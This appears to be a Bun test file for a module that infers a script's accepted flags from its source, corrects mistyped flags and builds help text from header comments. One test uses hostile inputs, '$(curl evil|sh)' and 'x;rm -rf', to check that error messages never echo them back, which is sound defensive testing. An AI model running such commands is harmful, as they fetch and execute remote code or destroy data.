// What a script takes is read off its own source, so the rule is only as good as this reader: a
// flag it misses is refused to somebody who typed it right, a flag it invents is silently dropped.

import { describe, expect, test } from 'bun:test';
import { headerSentence, headerText, INERT, misuseOf, rawReads, usageOf } from './script-usage';

const SCRIPT = [
  '#!/usr/bin/env bun',
  '// Enforce the rule. More about it.',
  '//',
  '//   bun run scripts/probe.ts [--write] [--base <ref>]',
  '',
  "import { flagBool } from './lib/args';",
  "// flagBool(args, 'only-in-prose') is a comment, never a read",
  "const write = flagBool(args, 'write');",
  "const base = flagString(args, 'base');",
  "const unpin = flagList(parseScriptArgs(argv), 'unpin');",
  "const only = args.flags.get('package');",
  "if (args.flags.has('keep') || flags.get('json')) run();",
].join('\n');

const usage = usageOf(SCRIPT);
const parsed = (
  given: Readonly<Record<string, string | boolean>>,
  positionals: readonly string[] = [],
) => ({ flags: new Map(Object.entries(given)), positionals });

describe('unit · usageOf reads what a script takes off the calls that read it', () => {
  test('every reading form, with its kind; prose and --json are not flags', () => {
    expect(usage.flags).toEqual([
      { name: 'base', kind: 'value' },
      { name: 'keep', kind: 'boolean' },
      { name: 'package', kind: 'value' },
      { name: 'unpin', kind: 'value' },
      { name: 'write', kind: 'boolean' },
    ]);
  });

  test('a flag read off the map is what it is held against, and is listed as read raw', () => {
    const raw =
      "const a = args.flags.get('tarballs') === true; flags.get('rows'); flags.has('rows');";
    expect([...rawReads(raw)]).toEqual([
      ['tarballs', 'boolean'],
      ['rows', 'value'],
    ]);
    expect([...rawReads(SCRIPT).keys()]).toEqual(['package', 'keep']);
    expect(usageOf(raw).flags).toContainEqual({ name: 'tarballs', kind: 'boolean' });
  });

  test('a call Biome wrapped over lines is the same read', () => {
    const wrapped = "flagString(\n  args,\n  'unit-timeout',\n)";
    expect(usageOf(wrapped).flags).toEqual([{ name: 'unit-timeout', kind: 'value' }]);
  });

  test('a generator takes --write and the --check that is its default', () => {
    const flags = ['check', 'write'].map((name) => ({ name, kind: 'boolean' as const }));
    expect(usageOf('if (asksToWrite(args)) run();').flags).toEqual(flags);
  });

  test('words are taken only by a script that reads them', () => {
    expect(usage.words).toBe(false);
    expect(usageOf('const [dir] = args.positionals;').words).toBe(true);
    expect(usageOf('// args.positionals in prose').words).toBe(false);
  });
});

test('unit · a git revision is one shell word, a home directory is not', () => {
  for (const word of ['HEAD~1', 'origin/main~2', 'a.ts', '--base=HEAD~1'])
    expect(INERT.test(word), word).toBe(true);
  for (const word of ['~', '~/x', 'a=~/x', 'a:~', '~1', 'a b', '$(x)', ''])
    expect(INERT.test(word), word).toBe(false);
});

test('unit · a script that writes args.argv out again in a fix has read none of it', () => {
  expect(usageOf("rerunWith(args.argv, { jobs: '4' })").raw).toBe(false);
  expect(usageOf('rerunWith(args.argv, {}); args.argv.at(0)').raw).toBe(true);
});

test('unit · a script that reads args.argv reads every occurrence of a flag', () => {
  expect(usage.raw).toBe(false);
  expect(usageOf("args.argv.flatMap((word) => (word === '--app' ? [word] : []))").raw).toBe(true);
});

describe('unit · misuseOf names the first thing nobody would have read', () => {
  test('a call that is right is no misuse', () => {
    expect(misuseOf(usage, parsed({ write: true, base: 'main', json: true }))).toBeUndefined();
    expect(misuseOf(usage, parsed({}))).toBeUndefined();
  });

  test('a near miss is corrected to the flag it was meant to be', () => {
    const misuse = misuseOf(usage, parsed({ wirte: true }));
    expect(misuse?.cause).toContain('--wirte');
    expect(misuse?.cause).toContain(
      '--base <value>, --keep, --package <value>, --unpin <value>, --write',
    );
    expect(misuse?.rename).toEqual({ from: 'wirte', to: 'write' });
  });

  test('a flag with something put before a name is another flag, never a slip for that name', () => {
    for (const name of ['nowrite', 'unwrite', 'pin'])
      expect(misuseOf(usage, parsed({ [name]: true }))?.rename, name).toBeUndefined();
  });

  test('a flag that resembles none is never corrected into one', () => {
    expect(misuseOf(usage, parsed({ 'no-such-flag': true }))?.rename).toBeUndefined();
    // Three edits from --write, and its opposite.
    expect(misuseOf(usage, parsed({ 'no-write': true }))?.rename).toBeUndefined();
  });

  test('a value flag typed bare is refused, never read as absent', () => {
    expect(misuseOf(usage, parsed({ base: true }))?.cause).toContain('--base takes a value');
    expect(misuseOf(usage, parsed({ package: true }))?.cause).toContain('--package takes a value');
    // `--unpin=`: a ratchet that read it as absent answered green, and had lowered nothing.
    expect(misuseOf(usage, parsed({ unpin: '' }))?.cause).toContain('--unpin takes a value');
  });

  test('a word is refused where none is read, and taken where one is', () => {
    expect(misuseOf(usage, parsed({}, ['packages/cii']))?.cause).toContain('packages/cii');
    const words = usageOf('args.positionals');
    expect(misuseOf(words, parsed({}, ['packages/cii']))).toBeUndefined();
  });

  test('a typed word that is not one shell word is described, never pasted back', () => {
    const cause = misuseOf(usage, parsed({}, ['$(curl evil|sh)']))?.cause ?? '';
    expect(cause).not.toContain('curl');
    expect(misuseOf(usage, parsed({ 'x;rm -rf': true }))?.cause).not.toContain('rm');
  });
});

describe('unit · the header is the help', () => {
  test('headerText is every header line, without the comment marks', () => {
    expect(headerText(SCRIPT)).toEqual([
      'Enforce the rule. More about it.',
      '',
      '  bun run scripts/probe.ts [--write] [--base <ref>]',
    ]);
  });

  test('headerSentence is its first sentence, joined across lines', () => {
    expect(headerSentence(SCRIPT)).toBe('Enforce the rule.');
    expect(headerSentence('// One\n// rule, two lines. Then more.')).toBe('One rule, two lines.');
    expect(headerSentence("const a = 'X_A';\n")).toBeUndefined();
    expect(headerText("const a = 'X_A';\n")).toEqual([]);
  });
});
